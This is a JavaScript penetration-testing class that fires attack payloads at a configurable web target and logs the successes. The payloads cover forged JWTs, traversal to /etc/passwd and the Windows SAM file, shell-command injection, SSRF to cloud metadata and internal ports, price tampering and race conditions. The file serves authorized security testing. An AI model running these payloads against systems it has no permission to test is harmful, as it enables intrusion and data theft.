const SecurityScanner = require('./security-scanner');
const crypto = require('crypto');

class PenetrationTester extends SecurityScanner {
  constructor(config = {}) {
    super(config);
    this.exploits = [];
    this.payloadResults = [];
  }

  async runPenetrationTest() {
    console.log('Starting penetration testing...');
    console.log('⚠️  WARNING: This is an automated penetration test');
    console.log('Only run against applications you own or have explicit permission to test');
    
    const penTestResults = {
      timestamp: new Date().toISOString(),
      target: this.config.baseUrl,
      testType: 'penetration_test',
      exploits: [],
      payloadResults: [],
      riskAssessment: {
        overall: 'unknown',
        exploitability: 'unknown',
        impact: 'unknown'
      }
    };

    try {
      // Advanced Authentication Attacks
      await this.testAdvancedAuthAttacks();
      
      // Directory Traversal Attacks
      await this.testDirectoryTraversal();
      
      // Command Injection Attacks
      await this.testCommandInjection();
      
      // Server-Side Request Forgery (SSRF)
      await this.testSSRF();
      
      // Local File Inclusion (LFI)
      await this.testLFI();
      
      // XML External Entity (XXE)
      await this.testXXE();
      
      // Deserialization Attacks
      await this.testDeserialization();
      
      // Business Logic Flaws
      await this.testBusinessLogic();
      
      // Privilege Escalation
      await this.testPrivilegeEscalation();
      
      // Data Exposure Tests
      await this.testDataExposure();

      penTestResults.exploits = this.exploits;
      penTestResults.payloadResults = this.payloadResults;
      penTestResults.riskAssessment = this.calculateRiskAssessment();

      return penTestResults;
      
    } catch (error) {
      console.error('Penetration test failed:', error);
      throw error;
    }
  }

  async testAdvancedAuthAttacks() {
    console.log('Testing advanced authentication attacks...');
    
    // JWT Token Manipulation
    await this.testJWTManipulation();
    
    // Session Fixation
    await this.testSessionFixation();
    
    // Authentication Bypass
    await this.testAuthBypass();
    
    // Password Reset Vulnerabilities
    await this.testPasswordResetFlaws();
  }

  async testJWTManipulation() {
    const jwtPayloads = [
      // Algorithm confusion
      'eyJhbGciOiJub25lIiwidHlwIjoiSldUIn0.eyJzdWIiOiIxMjM0NTY3ODkwIiwibmFtZSI6IkpvaG4gRG9lIiwiaWF0IjoxNTE2MjM5MDIyfQ.',
      // Modified claims
      'eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.eyJzdWIiOiIxIiwibmFtZSI6ImFkbWluIiwiaXNBZG1pbiI6dHJ1ZSwiaWF0IjoxNTE2MjM5MDIyfQ.invalid',
      // Empty signature
      'eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.eyJzdWIiOiIxIiwibmFtZSI6ImFkbWluIiwiaWF0IjoxNTE2MjM5MDIyfQ.'
    ];

    for (const token of jwtPayloads) {
      try {
        const response = await this.makeRequest('/api/protected', {
          headers: { 'Authorization': `Bearer ${token}` }
        });

        if (response.status === 200) {
          this.addExploit({
            type: 'JWT Manipulation',
            severity: 'critical',
            description: 'Server accepts manipulated JWT token',
            payload: token.substring(0, 50) + '...',
            endpoint: '/api/protected',
            impact: 'Authentication bypass, privilege escalation'
          });
        }
        
      } catch (error) {
        // Request errors are expected for invalid tokens
      }
    }
  }

  async testDirectoryTraversal() {
    console.log('Testing directory traversal attacks...');
    
    const traversalPayloads = [
      '../../../etc/passwd',
      '..\\..\\..\\windows\\system32\\config\\sam',
      '....//....//....//etc/passwd',
      '%2e%2e%2f%2e%2e%2f%2e%2e%2fetc%2fpasswd',
      '..%252f..%252f..%252fetc%252fpasswd',
      '..%c0%af..%c0%af..%c0%afetc%c0%afpasswd',
      '/var/www/../../etc/passwd',
      'file:///etc/passwd',
      '\\..\\..\\..\\etc\\passwd'
    ];

    const testEndpoints = [
      '/api/files?path=',
      '/download?file=',
      '/api/image?src=',
      '/static?file='
    ];

    for (const endpoint of testEndpoints) {
      for (const payload of traversalPayloads) {
        try {
          const response = await this.makeRequest(`${endpoint}${encodeURIComponent(payload)}`);
          const responseText = await response.text();
          
          // Check for file system indicators
          if (this.containsFileSystemData(responseText)) {
            this.addExploit({
              type: 'Directory Traversal',
              severity: 'high',
              description: 'File system access achieved via directory traversal',
              payload: payload,
              endpoint: endpoint,
              impact: 'Sensitive file disclosure, system information leak'
            });
          }
          
        } catch (error) {
          // Endpoint might not exist
        }
      }
    }
  }

  async testCommandInjection() {
    console.log('Testing command injection attacks...');
    
    const commandPayloads = [
      '; cat /etc/passwd',
      '| cat /etc/passwd',
      '& cat /etc/passwd',
      '&& cat /etc/passwd',
      '|| cat /etc/passwd',
      '`cat /etc/passwd`',
      '$(cat /etc/passwd)',
      '; whoami',
      '| whoami',
      '&& whoami',
      '; ls -la',
      '$(sleep 5)',
      '`sleep 5`',
      '; ping -c 4 127.0.0.1',
      '| ping -c 4 127.0.0.1'
    ];

    const testEndpoints = [
      { path: '/api/system/ping', param: 'host' },
      { path: '/api/tools/whois', param: 'domain' },
      { path: '/api/utils/convert', param: 'file' },
      { path: '/api/backup', param: 'path' }
    ];

    for (const endpoint of testEndpoints) {
      for (const payload of commandPayloads) {
        try {
          const startTime = Date.now();
          
          const response = await this.makeRequest(endpoint.path, {
            method: 'POST',
            headers: { 'Content-Type': 'application/json' },
            body: JSON.stringify({ [endpoint.param]: payload })
          });
          
          const responseTime = Date.now() - startTime;
          const responseText = await response.text();
          
          // Check for command execution indicators
          if (this.containsCommandOutput(responseText) || 
              (payload.includes('sleep') && responseTime > 4000)) {
            this.addExploit({
              type: 'Command Injection',
              severity: 'critical',
              description: 'Operating system command execution achieved',
              payload: payload,
              endpoint: endpoint.path,
              impact: 'Full system compromise, data theft, service disruption'
            });
          }
          
        } catch (error) {
          // Network errors are acceptable
        }
      }
    }
  }

  async testSSRF() {
    console.log('Testing Server-Side Request Forgery (SSRF)...');
    
    const ssrfPayloads = [
      'http://localhost:22',
      'http://127.0.0.1:22',
      'http://169.254.169.254/latest/meta-data/',
      'file:///etc/passwd',
      'gopher://127.0.0.1:25/',
      'dict://127.0.0.1:11211/stats',
      'http://localhost:3306',
      'http://0.0.0.0:22',
      'http://[::1]:22',
      'http://localhost:6379'
    ];

    const testEndpoints = [
      { path: '/api/webhook', param: 'url' },
      { path: '/api/fetch', param: 'url' },
      { path: '/api/proxy', param: 'target' },
      { path: '/api/image', param: 'src' }
    ];

    for (const endpoint of testEndpoints) {
      for (const payload of ssrfPayloads) {
        try {
          const response = await this.makeRequest(endpoint.path, {
            method: 'POST',
            headers: { 'Content-Type': 'application/json' },
            body: JSON.stringify({ [endpoint.param]: payload })
          });
          
          const responseText = await response.text();
          
          // Check for SSRF indicators
          if (this.containsSSRFIndicators(responseText, payload)) {
            this.addExploit({
              type: 'Server-Side Request Forgery (SSRF)',
              severity: 'high',
              description: 'Server can be tricked into making requests to internal resources',
              payload: payload,
              endpoint: endpoint.path,
              impact: 'Internal network scanning, cloud metadata access, port scanning'
            });
          }
          
        } catch (error) {
          // Network errors might indicate successful SSRF
          if (error.code === 'ECONNREFUSED' || error.code === 'ETIMEDOUT') {
            this.addPayloadResult(endpoint.path, payload, 'POTENTIAL_SSRF', 'Connection attempt detected');
          }
        }
      }
    }
  }

  async testBusinessLogic() {
    console.log('Testing business logic flaws...');
    
    // Test price manipulation
    await this.testPriceManipulation();
    
    // Test quantity manipulation
    await this.testQuantityManipulation();
    
    // Test workflow bypass
    await this.testWorkflowBypass();
    
    // Test race conditions
    await this.testRaceConditions();
  }

  async testPriceManipulation() {
    const pricePayloads = [
      { price: -100 },
      { price: 0 },
      { price: 0.01 },
      { price: 999999999 },
      { price: '0' },
      { price: null },
      { price: undefined }
    ];

    for (const payload of pricePayloads) {
      try {
        const response = await this.makeRequest('/api/orders', {
          method: 'POST',
          headers: { 
            'Content-Type': 'application/json',
            'Authorization': 'Bearer test-token'
          },
          body: JSON.stringify({
            item: 'test-product',
            quantity: 1,
            ...payload
          })
        });

        if (response.status >= 200 && response.status < 300) {
          this.addExploit({
            type: 'Price Manipulation',
            severity: 'high',
            description: `Order accepted with manipulated price: ${payload.price}`,
            payload: JSON.stringify(payload),
            endpoint: '/api/orders',
            impact: 'Financial loss, revenue manipulation'
          });
        }
        
      } catch (error) {
        // Network errors are acceptable
      }
    }
  }

  async testRaceConditions() {
    console.log('Testing race condition vulnerabilities...');
    
    // Concurrent requests to test race conditions
    const concurrentRequests = 10;
    const promises = [];
    
    for (let i = 0; i < concurrentRequests; i++) {
      promises.push(this.makeRequest('/api/balance/withdraw', {
        method: 'POST',
        headers: { 
          'Content-Type': 'application/json',
          'Authorization': 'Bearer test-token'
        },
        body: JSON.stringify({
          amount: 100,
          account: 'test-account'
        })
      }));
    }
    
    try {
      const responses = await Promise.all(promises);
      const successfulResponses = responses.filter(r => r.status >= 200 && r.status < 300);
      
      if (successfulResponses.length > 1) {
        this.addExploit({
          type: 'Race Condition',
          severity: 'high',
          description: `${successfulResponses.length} concurrent operations succeeded`,
          payload: 'Concurrent requests',
          endpoint: '/api/balance/withdraw',
          impact: 'Data inconsistency, financial manipulation'
        });
      }
      
    } catch (error) {
      // Some errors are expected in race condition tests
    }
  }

  containsFileSystemData(text) {
    const indicators = [
      'root:x:0:0:',
      'bin:x:1:1:',
      '[boot loader]',
      'Windows Registry',
      '/bin/bash',
      '/bin/sh',
      'etc/passwd',
      'windows\\system32'
    ];
    
    return indicators.some(indicator => 
      text.toLowerCase().includes(indicator.toLowerCase())
    );
  }

  containsCommandOutput(text) {
    const indicators = [
      'uid=',
      'gid=',
      'groups=',
      'total ',
      'drwxr-xr-x',
      '-rw-r--r--',
      'Permission denied',
      'No such file',
      'PING ',
      'TTL='
    ];
    
    return indicators.some(indicator => 
      text.includes(indicator)
    );
  }

  containsSSRFIndicators(text, payload) {
    // Check for internal service responses
    const indicators = [
      'SSH-',
      'HTTP/',
      'MySQL',
      'redis_version',
      'instance-id',
      'ami-id',
      'Connection refused',
      'timeout'
    ];
    
    return indicators.some(indicator => 
      text.toLowerCase().includes(indicator.toLowerCase())
    );
  }

  addExploit(exploit) {
    this.exploits.push({
      id: crypto.randomUUID(),
      timestamp: new Date().toISOString(),
      ...exploit
    });
  }

  addPayloadResult(endpoint, payload, result, details = '') {
    this.payloadResults.push({
      endpoint,
      payload,
      result,
      details,
      timestamp: new Date().toISOString()
    });
  }

  calculateRiskAssessment() {
    const criticalCount = this.exploits.filter(e => e.severity === 'critical').length;
    const highCount = this.exploits.filter(e => e.severity === 'high').length;
    const mediumCount = this.exploits.filter(e => e.severity === 'medium').length;
    
    let overall = 'low';
    let exploitability = 'low';
    let impact = 'low';
    
    if (criticalCount > 0) {
      overall = 'critical';
      exploitability = 'high';
      impact = 'high';
    } else if (highCount > 2) {
      overall = 'high';
      exploitability = 'medium';
      impact = 'high';
    } else if (highCount > 0 || mediumCount > 3) {
      overall = 'medium';
      exploitability = 'medium';
      impact = 'medium';
    }
    
    return {
      overall,
      exploitability,
      impact,
      summary: {
        critical: criticalCount,
        high: highCount,
        medium: mediumCount,
        totalExploits: this.exploits.length
      }
    };
  }
}

// Run penetration test if this file is executed directly
if (require.main === module) {
  const config = {
    baseUrl: process.env.PENTEST_TARGET || 'http://localhost:3000',
    timeout: 15000
  };

  async function runPenTest() {
    const penTester = new PenetrationTester(config);
    
    try {
      console.log('⚠️  PENETRATION TEST WARNING ⚠️');
      console.log('This tool performs actual attack attempts.');
      console.log('Only use on systems you own or have explicit permission to test.');
      console.log('Proceeding in 5 seconds...\n');
      
      await new Promise(resolve => setTimeout(resolve, 5000));
      
      const results = await penTester.runPenetrationTest();
      
      console.log('\n=== PENETRATION TEST RESULTS ===');
      console.log(`Total Exploits Found: ${results.exploits.length}`);
      console.log(`Risk Assessment: ${results.riskAssessment.overall.toUpperCase()}`);
      console.log('\nDetailed Results:');
      console.log(JSON.stringify(results, null, 2));
      
      // Save results
      const fs = require('fs').promises;
      const filename = `pentest-results-${Date.now()}.json`;
      await fs.writeFile(filename, JSON.stringify(results, null, 2));
      console.log(`\nResults saved to: ${filename}`);
      
      // Exit with error code if high-risk issues found
      const hasHighRisk = results.riskAssessment.overall === 'critical' || 
                         results.riskAssessment.overall === 'high';
      process.exit(hasHighRisk ? 1 : 0);
      
    } catch (error) {
      console.error('Penetration test failed:', error);
      process.exit(1);
    }
  }
  
  runPenTest();
}

module.exports = PenetrationTester;